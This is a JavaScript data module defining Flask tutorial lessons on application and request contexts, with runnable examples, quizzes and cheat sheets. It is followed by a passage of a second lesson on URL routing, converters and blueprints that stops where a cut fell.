import { lesson } from '../mk.js';

export default {
/* == flask-app-context == */
'flask-app-context': lesson({
  min: 34,
  learn: ["Say why a global `request` never mixes up two visitors","Tell the application context and the request context apart","Use `g` for one request, and know why it is no cache","Read and repair “Working outside of application context”","Build the app in a factory and bind the extensions in `init_app`","Hand work to a thread or a script without losing the context"],
  met: ["Input", "Operation", "Result"],
  boxes: [["app","The app","server","routes and config, one per process"],["actx","App context","layers","current_app and g"],["rctx","Request context","globe","request and session"],["out","Outside","clock","scripts, threads, tests"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "One name for all", h: "Whose request is `request`?", 
      p: ["A neighbourhood runs a tool library: whoever needs a drill borrows one for the weekend. The site is written in Flask, and the view that lends a tool begins with `from flask import request` and then reads `request.form[\"tool\"]`. So `request` is a name at the top of the module, the same object for the whole program. At the same moment Mia borrows the drill in one thread and Ben returns a ladder in another. Why does Mia’s view never see Ben’s form?",
          "In other frameworks the request is an argument of the function, and the question does not come up. Flask chose the other way: views stay short, and helper functions three levels deep can read the request without everybody passing it on. The price is a rule that every beginner meets as an error message: *Working outside of application context*. Whoever knows how the trick works can read that message, repair it in a minute, and write scripts, tests and threads that behave."],
      c: ["key","`request` is one global name, but it leads each request to its own object."], on: ["rctx"], o: {"mem":{"l":"One name for all","c":["Mia sends tool=drill, Ben sends tool=ladder","both views read request.form[\"tool\"]","drill for Mia, ladder for Ben"],"hl":[2]}},
      f: [["rctx","mem","good","both views read request.form[\"tool\"]"]], note: "from flask import request   # the same line for all threads", m: ["Mia sends tool=drill, Ben sends tool=ladder","both views read request.form[\"tool\"]","drill for Mia, ladder for Ben"] },
    { tag: "THEORY", n: "The proxy", h: "What is `request` really?", 
      p: ["It is not a request at all. `type(request)` is `LocalProxy`, a small object from Werkzeug that owns nothing. When you read `request.form`, the proxy looks up which request belongs to the code that is running right now, and passes the question on to that object. The place where it looks is a **context variable** from the module `contextvars`. Each thread has its own values of it, and each asyncio task as well, so two views that run at the same time look into two different drawers.",
          "The proxy forwards almost everything: attributes, `len()`, `==`, `bool()`. Even `isinstance(request, Request)` is true, because the proxy pretends to have the other class. Only `type(request)` gives it away. The difference matters when you *keep* the proxy, for example in a list or as an argument for a thread. Then you keep the deputy and not the request: later it points to another request, or to nothing. `request._get_current_object()` gives the real one."],
      c: ["key","`request`, `session`, `g` and `current_app` are proxies. They look up the real object anew at every access."], on: ["rctx"], o: {"mem":{"l":"The proxy","c":["the same expression request.path in two threads","each looks into its own context variable","/drill and /ladder"],"hl":[2]}},
      f: [["rctx","mem","good","each looks into its own context variable"]], note: "request._get_current_object()   # the real Request behind the proxy", m: ["the same expression request.path in two threads","each looks into its own context variable","/drill and /ladder"] },
    { tag: "CONCEPT", n: "Two contexts", h: "What is pushed when a request comes in?", 
      p: ["Before Flask calls your view it lays two things on the desk. The **application context** says which app is at work: it holds `current_app` and `g`. The **request context** holds `request` and `session`. When the answer has gone out, both are cleared away. In a normal view you never notice that there are two, because they come and go together. You notice it in a script: there is an app, but nobody has sent a request, so you can push the first one alone with `with app.app_context():`.",
          "So there are four names in two pairs. Whoever needs the configuration or the database asks for `current_app`, and this works in a view, in a command and in a worker. Whoever needs the visitor asks for `request`, and this works only when there is one. A function that reads `request` can therefore never be used in a nightly job. In Flask 3.2, which is in preparation, both contexts are merged into one object. The four names keep their meaning."],
      c: ["key","App context: `current_app`, `g`. Request context: `request`, `session`. A request brings both, a script only the first."], on: ["actx"], o: {"mem":{"l":"Two contexts","c":["nightly script, no visitor","with app.app_context(): current_app.config[\"LOAN_DAYS\"]","7, but request raises RuntimeError"],"hl":[2]}},
      f: [["actx","mem","good","with app.app_context(): current_app.config[\"LOAN_DAYS\"]"]], note: "with app.app_context(): send_reminders()", m: ["nightly script, no visitor","with app.app_context(): current_app.config[\"LOAN_DAYS\"]","7, but request raises RuntimeError"],
      table: [["name","context","in a nightly script"],["current_app","application","after app.app_context()"],["g","application","after app.app_context()"],["request","request","no"],["session","request","no"]] },
    { tag: "CONCEPT", n: "A request’s life", h: "In which order does everything happen?", 
      p: ["First the contexts are pushed. Then the functions marked with `before_request` run in the order in which they were registered; if one of them returns something, that is already the answer, and the view is skipped. This is where a login check belongs. Then the view runs. After it the functions of `after_request` get the response and must return one; they run in **reverse** order, like taking off clothes. They are the place for extra headers.",
          "At the end come `teardown_request` and `teardown_appcontext`. They run even when the view raised an exception, and they receive that exception or None. So this is where a database connection is given back. What they return is ignored, and the answer can no longer be changed. A detail that surprises many people: `after_request` also runs after an unhandled error, because Flask first makes a page with status 500 out of it. But if one `after_request` function fails itself, those behind it are skipped. Teardown is the reliable place."],
      c: ["key","before (in order) → view → after (in reverse) → teardown (always, with the exception or None)."], on: ["rctx"], o: {"mem":{"l":"A request’s life","c":["the view raises ZeroDivisionError","after_request sees status 500","teardown_request receives the exception"],"hl":[2]}},
      f: [["rctx","mem","good","after_request sees status 500"]], note: "before → view → after(response) → teardown(exception)", m: ["the view raises ZeroDivisionError","after_request sees status 500","teardown_request receives the exception"] },
    { tag: "CONCEPT", n: "g", h: "Where do you put something for one request?", 
      p: ["The view, a decorator and two helper functions all need the database connection and the user. You could pass both everywhere. Or you put them on `g`, an empty object that Flask creates for every application context, so for every request a new one. The usual pattern is a function that opens lazily: `if \"db\" not in g: g.db = connect()`, then `return g.db`. A request that needs no database never opens one, and a request that asks five times gets the same connection five times.",
          "The counterpart belongs to it: a function with `@app.teardown_appcontext` that takes the connection out with `g.pop(\"db\", None)` and closes it. Use `pop` with a default, because perhaps nobody asked for a connection. The name `g` stands for *global*, and that is misleading: it is global within one request and gone after it. So it is no cache and no place for the shopping basket. What should survive until the next click belongs into the session, the database or a cache."],
      c: ["key","`g` lives as long as one context. Open lazily, close in `teardown_appcontext`."], on: ["actx"], o: {"mem":{"l":"g","c":["get_db() called three times in one request","the first call opens, the others find g.db","1 connection, closed in teardown"],"hl":[2]}},
      f: [["actx","mem","good","the first call opens, the others find g.db"]], note: "db = g.pop(\"db\", None);  if db is not None: db.close()", m: ["get_db() called three times in one request","the first call opens, the others find g.db","1 connection, closed in teardown"] },
    { tag: "PROBLEM", n: "Outside", h: "What does “Working outside of application context” want to tell you?", 
      p: ["You start a small script: `from tools import count_loans; print(count_loans())`. The function reads `current_app.config` and Python answers with a RuntimeError: *Working outside of application context.* Nothing is broken. The proxy looked for the current app, and there is none, since nobody pushed a context. Flask cannot guess: a process may contain two apps. The cure is one line around the call: `with app.app_context():`. For commands started with `flask …` this has already been done.",
          "The second message, *Working outside of request context*, means something else. There may be an app, but no visitor. A context manager would silence it, `app.test_request_context()`, but outside of tests that is a wrong repair: you would invent a visitor. The right one is to change the function. Let it take what it needs as a parameter, `remind(user_id)` in place of `request.args[\"user\"]`. A third form of the same error is code at the top of a module that reads `current_app` while it is being imported."],
      c: ["warn","No app context: push one. No request context: do not invent a request, pass the value as an argument."], bad: ["out"], o: {"mem":{"l":"Outside","c":["python -c \"from tools import count_loans; count_loans()\"","no context is pushed","RuntimeError: Working outside of application context."],"hl":[2]}},
      f: [["out","mem","bad","no context is pushed"]], note: "with app.app_context():  print(count_loans())", m: ["python -c \"from tools import count_loans; count_loans()\"","no context is pushed","RuntimeError: Working outside of application context."] },
    { tag: "SOLUTION", n: "The factory", h: "Why a function `create_app()`?", 
      p: ["The first version of the site had `app = Flask(__name__)` at the top of a module, and everything imported it. Then the tests wanted another database, but the app was finished as soon as somebody imported the module. And `models.py` imported `app`, while `app.py` imported `models`: a circular import. An **application factory** ends both. It is an ordinary function, `create_app(config=None)`, that creates the app, loads the configuration, binds the extensions, registers the blueprints and returns the app.",
          "Now each test builds its own app with its own database, and nothing happens when a module is imported. `flask --app tools run` finds a function with the name `create_app` or `make_app` by itself, and gunicorn takes `\"tools:create_app()\"`. The other modules no longer know an `app`, so they use `current_app`. That is the real reason why this proxy exists. The configuration is laid in layers: defaults in the code, then a file, then the environment with `app.config.from_prefixed_env()`, then what the test passes."],
      c: ["key","No app at the top of a module. A function builds it, and everybody else says `current_app`."], on: ["app"], o: {"mem":{"l":"The factory","c":["create_app({\"DATABASE\": \":memory:\"}) in each test","a new app each time","no test sees the data of another"],"hl":[2]}},
      f: [["app","mem","good","a new app each time"]], note: "gunicorn \"tools:create_app()\"", m: ["create_app({\"DATABASE\": \":memory:\"}) in each test","a new app each time","no test sees the data of another"] },
    { tag: "CONCEPT", n: "Extensions", h: "How does one `db` serve several apps?", 
      p: ["An extension such as Flask-SQLAlchemy is created without an app at the top of a module: `db = SQLAlchemy()`. In the factory you say `db.init_app(app)`. The object therefore exists before there is an app, and it can be imported everywhere. What belongs to one app, the address of the database and the pool of connections, it must not store on itself, or else the second app would overwrite the first. It is put into the dict `app.extensions[\"sqlalchemy\"]`.",
          "When you call `db.session` in a view, the extension asks `current_app` for the app and finds its own state in there. So extensions too need a context, and that explains the famous error for `db.create_all()` in a script. The same pattern is good for your own helpers, for example a client of a payment service: a class with `init_app(self, app)` which sets defaults with `app.config.setdefault(…)`, registers a teardown function, and stores its state in `app.extensions`."],
      c: ["key","Create without an app, bind with `init_app(app)`, keep the state in `app.extensions`, find it through `current_app`."], on: ["app"], o: {"mem":{"l":"Extensions","c":["two apps, one Stock object","stock.init_app(a); stock.init_app(b)","each app has its own entry in app.extensions"],"hl":[2]}},
      f: [["app","mem","good","stock.init_app(a); stock.init_app(b)"]], note: "db = SQLAlchemy()   …   db.init_app(app)", m: ["two apps, one Stock object","stock.init_app(a); stock.init_app(b)","each app has its own entry in app.extensions"] },
    { tag: "PROBLEM", n: "Threads", h: "Why is the request gone in a thread?", 
      p: ["After lending a tool the site sends a mail, and because that takes two seconds, somebody writes `Thread(target=send_mail).start()`. In `send_mail` stands `request.form[\"email\"]`, and it fails with *Working outside of request context*. A new thread starts with empty context variables, so there is no drawer for the proxy. (The free-threaded build since 3.14 hands down a copy, but do not build on that.) And even if it had one, the request may be finished already, and its connection closed.",
          "The clean way: read the **values** in the view and pass them, `Thread(target=send_mail, args=(email, tool))`. If the thread needs the configuration, pass the real app, `current_app._get_current_object()`, and open a new context in the thread. Never pass the proxy itself. Flask also has `copy_current_request_context`, a decorator that takes the request along, but then two threads share one request object. For mails that must not get lost, a thread is the wrong tool anyway: when the process restarts, it dies too. That is the job of a queue."],
      c: ["warn","Pass plain values to threads. The real app through `current_app._get_current_object()`, never the proxy."], bad: ["out"], o: {"mem":{"l":"Threads","c":["thread reads request.form","its context is empty","RuntimeError; with args=(\"mia@…\", \"drill\") it works"],"hl":[2]}},
      f: [["out","mem","bad","its context is empty"]], note: "app = current_app._get_current_object();  Thread(target=work, args=(app, email))", m: ["thread reads request.form","its context is empty","RuntimeError; with args=(\"mia@…\", \"drill\") it works"] },
    { tag: "CONCEPT", n: "Commands and the shell", h: "How do you run code with the app but without a visitor?", 
      p: ["Reminders for overdue tools go out every night. This is a job for a command: a function with `@app.cli.command(\"remind\")`, and in a blueprint with `@bp.cli.command`. Then `flask --app tools remind` builds the app with your factory, pushes the application context and calls the function. `current_app`, `g` and the database work as in a view; `request` does not exist. The arguments are described with Click, the library below it: `@click.argument(\"days\", type=int)`.",
          "For trying something out there is `flask shell`, a Python prompt in which the context is already there. With `@app.shell_context_processor` you put your models and `db` into it, so that nobody has to import them. One trap concerns long jobs: `g` and the database session live as long as the context, so in a script that runs for an hour they live for an hour. Open a new context for each piece of work, with a `with` in the loop, and connections are given back in between."],
      c: ["key","`flask <command>` pushes the app context for you. A long job opens a new context for each piece."], on: ["out"], o: {"mem":{"l":"Commands and the shell","c":["cron at 02:00: flask --app tools remind","app context, no request","14 mails, and current_app.config works"],"hl":[2]}},
      f: [["out","mem","good","app context, no request"]], note: "@app.cli.command(\"remind\")", m: ["cron at 02:00: flask --app tools remind","app context, no request","14 mails, and current_app.config works"] },
    { tag: "CASE", n: "Tests", h: "How do you test a function that reads `request`?", 
      p: ["Mostly you do not have to: `client = app.test_client()` sends a real request through the whole app, and the contexts come by themselves. But after the call they are gone, so `g.user` cannot be looked at. With `with client:` around it the context of the last request stays open until the end of the block, and you can check `request.path`, `session` or `g`. If you want to test only a helper, `with app.test_request_context(\"/tools?q=drill\"):` builds a request without calling a view.",
          "There is a trap here that costs hours. Some test suites push `app.app_context()` in a fixture for the whole test. In Flask 3.1 a request reuses an app context of the same app that is already there. So all the requests of the test share **one** `g`: the user of the first call is still in there at the second, and a missing login check is never found. Flask 3.2 will always push a new one. Until then: open the context only around the lines that need it, and never around the calls of the client."],
      c: ["warn","Do not leave an app context open around client calls: in Flask 3.1 the requests then share one `g`."], on: ["out"], o: {"mem":{"l":"Tests","c":["g.user from request 1, context held by the fixture","request 2 without a login","still “Mia” in g"],"hl":[2]}},
      f: [["out","mem","good","request 2 without a login"]], note: "with app.test_request_context(\"/tools?q=drill\"): assert wanted() == \"drill\"", m: ["g.user from request 1, context held by the fixture","request 2 without a login","still “Mia” in g"] },
    { tag: "INTERVIEW", n: "Explain it", h: "How do you answer “How can request be global?”", 
      p: ["A good answer has three sentences. “`request` is a proxy. At each access it looks up the current request in a context variable, and every thread and every task has its own. Flask pushes the context before the view and pops it afterwards.” Then come the questions behind it. Why two contexts? Because commands and workers need the app but have no visitor. What is `g`? A drawer for one request. What came before contextvars? A stack of Werkzeug’s own for each thread or greenlet.",
          "Then usually: is that a good design? Be fair here. In its favour: short signatures, and helpers can read the user without everybody passing it on. Against it: dependencies are invisible. A function `price(tool)` that secretly reads `request.args` cannot be used in a job, and a type checker does not warn. A good rule: read the proxies only at the edge, in views and decorators. The functions below get plain values. So you keep the comfort, and the core can be tested without Flask."],
      c: ["key","Proxy + context variable + push and pop. Read the proxies at the edge, pass values to the core."], on: ["actx"], o: {"mem":{"l":"Explain it","c":["price(tool) reads request.args inside","used in the nightly job","RuntimeError; price(tool, days) works everywhere"],"hl":[2]}},
      f: [["actx","mem","good","used in the nightly job"]], note: "@bp.get(\"/price\")  →  price(tool, request.args.get(\"days\", 1, type=int))", m: ["price(tool) reads request.args inside","used in the nightly job","RuntimeError; price(tool, days) works everywhere"] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["Four names, two contexts: `current_app` and `g` belong to the app, `request` and `session` to the visitor. All four are proxies that look up the right object at each access, by a context variable that every thread and task has for itself. Flask pushes before the view and pops after it, and teardown functions always run. `g` is a drawer for one request. Outside of requests you push `app.app_context()` yourself, and commands do it for you.",
          "The tool library is built by `create_app()` now. Each test makes its own app, extensions are bound with `init_app`, and nobody imports `app` any more. The nightly reminder runs as `flask --app tools remind`, and the mail goes out with values instead of a proxy. One module has become long meanwhile: 40 routes stand below each other in the factory, for tools, loans, members and the admin area. How Flask finds the right one among them, and how you divide them up, is the next lesson."],
      c: ["key","Proxies at the edge, values in the core, a factory for the app, teardown for cleaning up."], on: ["app"], o: {"mem":{"l":"The rules","c":["request, session, g, current_app","proxy → context variable → real object","right for each thread"],"hl":[2]}},
      f: [["app","mem","good","proxy → context variable → real object"]], note: "push → before → view → after → teardown → pop", m: ["request, session, g, current_app","proxy → context variable → real object","right for each thread"] },
  ],
  code: { title: 'PYTHON', name: "two_visitors.py", lib: "Flask 3.1", src: `import threading
from flask import Flask, current_app, g, request

app = Flask("tools")
app.config["LOAN_DAYS"] = 7
both_inside = threading.Barrier(2)                  # both views are running at the same time

def label():                                        # three levels down, no request passed on
    return f"{g.member} borrows {request.args['tool']} for {current_app.config['LOAN_DAYS']} days"

@app.before_request
def who(): g.member = request.headers["X-Member"]

@app.get("/borrow")
def borrow():
    both_inside.wait(5)
    return label()

answers = {}
def visit(member, tool):
    answers[member] = app.test_client().get(f"/borrow?tool={tool}", headers={"X-Member": member}).text

threads = [threading.Thread(target=visit, args=a) for a in (("Mia", "a drill"), ("Ben", "a ladder"))]
for t in threads: t.start()
for t in threads: t.join()
for member in ("Mia", "Ben"): print(answers[member])

print(type(request).__name__)
for proxy, name in ((request, "path"), (current_app, "name")):
    try: getattr(proxy, name)
    except RuntimeError as why: print("RuntimeError:", str(why).splitlines()[0])

with app.app_context():                             # a script: the app is there, a visitor is not
    print(current_app.name, "request there?", bool(request))`, out: `Mia borrows a drill for 7 days
Ben borrows a ladder for 7 days
LocalProxy
RuntimeError: Working outside of request context.
RuntimeError: Working outside of application context.
tools request there? False
` },
  codes: [{ title: 'PYTHON', name: "life_of_a_request.py", lib: "Flask 3.1", src: `from flask import Flask, g, request

opened = []

class Connection:
    def __init__(self): opened.append(self); self.number = len(opened); print(f"   open connection {self.number}")
    def close(self): print(f"   close connection {self.number}")

def get_db():
    if "db" not in g: g.db = Connection()           # lazily, and once per request
    return g.db

def create_app(config=None):
    app = Flask("tools")
    app.logger.disabled = True                      # keep the traceback of /broken out of the output
    app.config.from_mapping(LOAN_DAYS=7)
    app.config.update(config or {})

    @app.before_request
    def first(): print("   before 1")
    @app.before_request
    def second():
        print("   before 2")
        if request.args.get("closed"): return "closed today", 503      # an answer: the view is skipped
    @app.after_request
    def a(response): print("   after a", response.status_code); return response
    @app.after_request
    def b(response): print("   after b", response.status_code); return response
    @app.teardown_appcontext
    def close(error):
        db = g.pop("db", None)
        if db: db.close()
        print("   teardown, error:", type(error).__name__ if error else None)

    @app.get("/tools")
    def tools(): return f"{get_db().number}, {get_db().number}, days: {app.config['LOAN_DAYS']}"
    @app.get("/broken")
    def broken(): get_db(); return 1 / 0
    return app

client = create_app({"LOAN_DAYS": 3}).test_client()
for path in ("/tools", "/broken", "/tools?closed=1"):
    print(path)
    answer = client.get(path)
    print("  ", answer.status_code, answer.text if answer.status_code != 500 else "error page")`, out: `/tools
   before 1
   before 2
   open connection 1
   after b 200
   after a 200
   close connection 1
   teardown, error: None
   200 1, 1, days: 3
/broken
   before 1
   before 2
   open connection 2
   after b 500
   after a 500
   close connection 2
   teardown, error: ZeroDivisionError
   500 error page
/tools?closed=1
   before 1
   before 2
   after b 503
   after a 503
   teardown, error: None
   503 closed today
` }, { title: 'PYTHON', name: "own_context.py", src: `"""The idea without Flask: a proxy, a context variable, push and pop."""
from contextvars import ContextVar, copy_context
from types import SimpleNamespace

_current = ContextVar("request")

class Proxy:
    def __init__(self, var, message): object.__setattr__(self, "_look_up", (var, message))
    def _get_current_object(self):
        var, message = object.__getattribute__(self, "_look_up")
        try: return var.get()
        except LookupError: raise RuntimeError(message) from None
    def __getattr__(self, name): return getattr(self._get_current_object(), name)
    def __setattr__(self, name, value): setattr(self._get_current_object(), name, value)
    def __repr__(self): return f"<Proxy for {self._get_current_object()!r}>"

request = Proxy(_current, "Working outside of request context.")

class RequestContext:
    def __init__(self, **values): self.request = SimpleNamespace(**values)
    def __enter__(self): self.token = _current.set(self.request); return self
    def __exit__(self, *error): _current.reset(self.token)

def helper(): return f"{request.member} wants the {request.tool}"

def view(member, tool):                              # a generator, so that two can be interleaved
    with RequestContext(member=member, tool=tool):
        yield "inside: " + helper()
        yield "still:  " + helper()

mia, ben = view("Mia", "drill"), view("Ben", "ladder")
in_mia, in_ben = copy_context(), copy_context()      # a context each, as threads and tasks have
print(in_mia.run(next, mia))
print(in_ben.run(next, ben))
print(in_mia.run(next, mia))                         # Ben came in between, and nothing is mixed up
print(in_ben.run(next, ben))
in_mia.run(mia.close); in_ben.run(ben.close)         # pop, each in its own context

with RequestContext(member="Zoe", tool="saw"):
    kept, real = request, request._get_current_object()
    print(helper())
print("the real one still knows:", real.tool)
try: kept.tool
except RuntimeError as why: print("the proxy:", why)`, out: `inside: Mia wants the drill
inside: Ben wants the ladder
still:  Mia wants the drill
still:  Ben wants the ladder
Zoe wants the saw
the real one still knows: saw
the proxy: Working outside of request context.
` }, { title: 'PYTHON', name: "tools_app.py", norun: true, src: `# tools/__init__.py
import click
from threading import Thread
from flask import Flask, current_app
from flask_sqlalchemy import SQLAlchemy

db = SQLAlchemy()                                    # no app yet: every module may import it

def create_app(config=None):
    app = Flask(__name__, instance_relative_config=True)
    app.config.from_mapping(LOAN_DAYS=7, SQLALCHEMY_DATABASE_URI="sqlite:///tools.db")
    app.config.from_pyfile("config.py", silent=True)         # instance/config.py, not in git
    app.config.from_prefixed_env()                           # FLASK_LOAN_DAYS=14 → LOAN_DAYS
    app.config.update(config or {})                          # what a test passes wins

    db.init_app(app)
    from .loans import bp as loans                           # here, so that nothing goes in circles
    app.register_blueprint(loans)

    @app.cli.command("remind")
    @click.option("--days", default=1)
    def remind(days):                                        # flask --app tools remind --days 2
        for loan in overdue(days): send_mail(loan.email, loan.tool.name)

    @app.shell_context_processor
    def names(): return {"db": db}                           # flask --app tools shell
    return app

# tools/loans.py: values and the real app go into the thread, never a proxy
def mail_later(email, tool):
    app = current_app._get_current_object()
    Thread(target=_mail, args=(app, email, tool), daemon=True).start()

def _mail(app, email, tool):
    with app.app_context():                                  # a context of its own
        connect(current_app.config["MAIL_SERVER"]).send(email, f"You borrowed: {tool}")` }],
  quiz: [["What is `flask.request`?",["The request object of the last visitor","A proxy that looks up the current request at each access","A copy of the request for each module"],1,"The real object lies in a context variable, one per thread or task."],["A script calls `current_app.config` and fails. What do you do?",["Import request too","Put `with app.app_context():` around the call","Set FLASK_DEBUG=1"],1,"There is an app, but nobody pushed its context."],["How long does something on `g` live?",["Until the process ends","Until the visitor logs out","As long as the application context, so mostly one request"],2,"g is no cache and no session."]],
  cheat: ["`current_app`, `g`: application context. `request`, `session`: request context. All four are proxies.","Order: push → `before_request` (in order) → view → `after_request` (reverse) → teardown (always) → pop.","Script or worker: `with app.app_context():`. `flask <command>` does it by itself.","“Outside of request context”: pass the value as an argument, do not invent a request.","`if \"db\" not in g: g.db = connect()`, close in `@app.teardown_appcontext` with `g.pop(\"db\", None)`.","Factory `create_app(config=None)`; extensions: `db = SQLAlchemy()`, later `db.init_app(app)`.","Threads: pass values and `current_app._get_current_object()`, never a proxy.","Tests: `with client:` keeps the context; `app.test_request_context(\"/x?q=1\")` for a helper."],
}),
/* == end flask-app-context == */
/* == flask-routing-blueprints == */
'flask-routing-blueprints': lesson({
  min: 34,
  learn: ["Explain what `@app.route` stores, and what an endpoint is","Use converters and write one of your own","Say which rule wins when several fit","Avoid the redirect trap of the final slash","Divide a site into blueprints, with hooks and error pages of their own","Lay out a larger project so that no import goes in circles"],
  met: ["Input", "Operation", "Result"],
  boxes: [["map","URL map","search","rules, methods, endpoints"],["conv","Converter","filter","text to value and back"],["bp","Blueprint","layers","a parcel of routes"],["app","The app","server","unpacks the parcels"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "Forty routes", h: "Which function belongs to this address?", 
      p: ["The tool library has grown. In one file stand 40 functions with `@app.route` above them: tools, loans, members, an admin area, an API for the phone app. Somebody looks for the page that extends a loan and scrolls. Two people work on different things and still have a conflict in the same file. A friend’s site, written with another framework, suddenly showed “Tool not found” for `/tools/new`, because a rule with a placeholder stood above it. In Flask that does not happen. Why not?",
          "So there are two questions. How does Flask find the one function for an address such as `/tools/7`, and what can you rely on when several rules fit? And how do you divide 40 routes so that each area can be read, tested and moved on its own? The answer to the first is the **URL map**, to the second the **blueprint**. In between lies `url_for`, the function that goes the other way and writes addresses, so that nobody has to type them."],
      c: ["key","Route: address → function. `url_for`: function → address. Blueprint: many routes in one parcel."], on: ["map"], o: {"mem":{"l":"Forty routes","c":["GET /tools/7","the URL map compares rules and methods","tool(id=7)"],"hl":[2]}},
      f: [["map","mem","good","the URL map compares rules and methods"]], note: "flask --app tools routes   # lists all of them", m: ["GET /tools/7","the URL map compares rules and methods","tool(id=7)"] },
    { tag: "CONCEPT", n: "The map", h: "What does `@app.route` really do?", 
      p: ["Very little. The decorator calls `app.add_url_rule(\"/tools/<int:id>\", endpoint=\"tool\", view_func=tool)` and gives your function back unchanged. Two tables are filled. The **URL map** knows rules: pattern, allowed methods, and a name, the **endpoint**. The dict `app.view_functions` knows which function belongs to that name. If you say nothing, the endpoint is the name of the function. So a request goes in two steps: address and method lead to an endpoint, and the endpoint leads to the function.",
          "Because the name is in between, two functions cannot have the same one. If you write your own decorator and forget `functools.wraps`, all your views are called `wrapper`, and at the second one Flask stops: *View function mapping is overwriting an existing endpoint function*. The same happens with a second function `show`. The order of the decorators matters too: `@app.route` belongs at the very top, because it registers what lies **below** it. If `@login_required` stands above it, the unprotected function is registered."],
      c: ["key","Rule → endpoint → function. `@app.route` stands on top, and your decorators use `functools.wraps`."], on: ["map"], o: {"mem":{"l":"The map","c":["@login_required above @app.get(\"/admin\")","the route knows the function without the check","/admin is open to everybody"],"hl":[2]}},
      f: [["map","mem","good","the route knows the function without the check"]], note: "app.add_url_rule(\"/tools/<int:id>\", endpoint=\"tool\", view_func=tool)", m: ["@login_required above @app.get(\"/admin\")","the route knows the function without the check","/admin is open to everybody"] },
    { tag: "CONCEPT", n: "Converters", h: "What does `<int:id>` do?", 
      p: ["A placeholder in angle brackets takes a piece of the address and passes it to the view as an argument of the same name. In front of the colon stands the **converter**. It has two jobs: it says what fits, and it turns the text into a value. `<int:id>` fits only digits and gives an `int`. If the text is `abc`, the rule does not fit at all, so the answer is 404, and your function is never called. You need no `try: int(id)`.",
          "Without a converter it is `string`: any text up to the next slash. `path` takes slashes as well, for example for files. `float` demands a dot, so `/f/1` does not fit. `uuid` gives a `UUID` object. `any(saw,drill)` allows only these words. Some details: `int` accepts no minus sign, unless you write `<int(signed=True):id>`, and `007` becomes 7, so one tool has several addresses. Limits are possible: `<int(min=1):id>`, `<string(length=2):lang>`."],
      c: ["key","The converter decides whether the rule fits, and turns text into a value. What does not fit is a 404."], on: ["conv"], o: {"mem":{"l":"Converters","c":["/tools/abc with the rule /tools/<int:id>","the rule does not fit","404, the view is not called"],"hl":[2]}},
      f: [["conv","mem","good","the rule does not fit"]], note: "@app.get(\"/tools/<int:id>\")", m: ["/tools/abc with the rule /tools/<int:id>","the rule does not fit","404, the view is not called"],
      table: [["converter","fits","value"],["string (default)","text without a slash","str"],["int","digits only, no minus","int"],["float","digits, dot, digits","float"],["path","text with slashes","str"],["uuid","a UUID","uuid.UUID"],["any(a,b)","one of these words","str"]] },
    { tag: "THEORY", n: "Which one wins?", h: "What if several rules fit?", 
      p: ["`/tools/new` fits `/tools/new` and also `/tools/<slug>`. In Django and Starlette the first one in the list wins, so the order in your file decides. Werkzeug, which does the routing for Flask, sorts by itself. Fixed text beats a placeholder. Among placeholders the narrow one beats the wide one: `int` before `string`, and `path` comes last because it swallows everything. So you may write the functions in any order, also spread over several files, and that is worth a lot with blueprints.",
          "Inside, the rules form a kind of tree that is walked along part by part: `tools`, then either `new` or a placeholder. If a branch leads nowhere, the search goes back and tries the next one. The method belongs to the search: if a rule fits by its text but not by its method, the search goes on, and only at the end comes **405** with a list of what would be allowed. Two rules with exactly the same pattern are a mistake that Flask does not report: the one registered first wins."],
      c: ["key","Fixed before variable, narrow before wide, `path` last. The order in the file does not matter."], on: ["map"], o: {"mem":{"l":"Which one wins?","c":["/tools/new with three rules","fixed text beats int and string","the form, not a tool called “new”"],"hl":[2]}},
      f: [["map","mem","good","fixed text beats int and string"]], note: "/tools/new  >  /tools/<int:id>  >  /tools/<slug>  >  /tools/<path:p>", m: ["/tools/new with three rules","fixed text beats int and string","the form, not a tool called “new”"] },
    { tag: "CONCEPT", n: "Methods", h: "Who answers a POST?", 
      p: ["Without anything else a route answers only GET. `@app.get`, `@app.post`, `@app.put`, `@app.patch` and `@app.delete` say it in the name; `@app.route(…, methods=[\"GET\", \"POST\"])` allows several. HEAD is added to every GET by itself, and OPTIONS is answered by Flask with the list of allowed methods. A wrong method gives 405 with the header `Allow`, not 404. So a client can tell “no such address” from “not like this”.",
          "One function for GET and POST that begins with `if request.method == \"POST\":` is common in old examples. Two functions are easier to read: one shows the form, one receives it. They need different names, but the same address. For objects with many methods there is `MethodView`, a class with the methods `get`, `put` and `delete`, registered by `add_url_rule(…, view_func=ToolView.as_view(\"tool\"))`. A new instance is created for each request, unless you set `init_every_request = False`. It is useful when you build ten similar ones, otherwise plain functions are clearer."],
      c: ["key","`@app.get`, `@app.post` … Wrong method: 405 with `Allow`. HEAD and OPTIONS come by themselves."], on: ["map"], o: {"mem":{"l":"Methods","c":["DELETE /tools/7, only GET is registered","the text fits, the method does not","405, Allow: GET, HEAD, OPTIONS"],"hl":[2]}},
      f: [["map","mem","good","the text fits, the method does not"]], note: "@app.post(\"/tools/<int:id>/loan\")", m: ["DELETE /tools/7, only GET is registered","the text fits, the method does not","405, Allow: GET, HEAD, OPTIONS"] },
    { tag: "PROBLEM", n: "The final slash", h: "Why is my form empty?", 
      p: ["`/tools` and `/tools/` are two different addresses, and Flask treats them in an unequal way. If the rule ends with a slash, `/tools/`, then it is like a folder: whoever asks for `/tools` is sent to `/tools/` with a redirect, status 308. If the rule ends **without** one, `/tools`, it is like a file: `/tools/` gives 404. No redirect takes place in this direction. So the same small mistake sometimes works and sometimes does not, and the browser even remembers the redirect.",
          "With forms this becomes unpleasant. Status 308 keeps the method and the body, so browsers send the POST again. But some simple clients, scripts and proxies do not follow a redirect at all, or turn it into a GET, and then the message is: “the API returns nothing”. The rule for a project: decide once. For an API without a slash everywhere. If you want no difference, set `app.url_map.strict_slashes = False` before the first route; then both are answered, and search engines see two addresses for one page."],
      c: ["warn","Rule with a slash: redirect 308. Rule without: 404. Decide on one form for the whole project."], bad: ["map"], o: {"mem":{"l":"The final slash","c":["rule /tools/ and a client that POSTs to /tools","308 to /tools/","a client that follows no redirects does nothing"],"hl":[2]}},
      f: [["map","mem","bad","308 to /tools/"]], note: "app.url_map.strict_slashes = False", m: ["rule /tools/ and a client that POSTs to /tools","308 to /tools/","a client that follows no redirects does nothing"] },
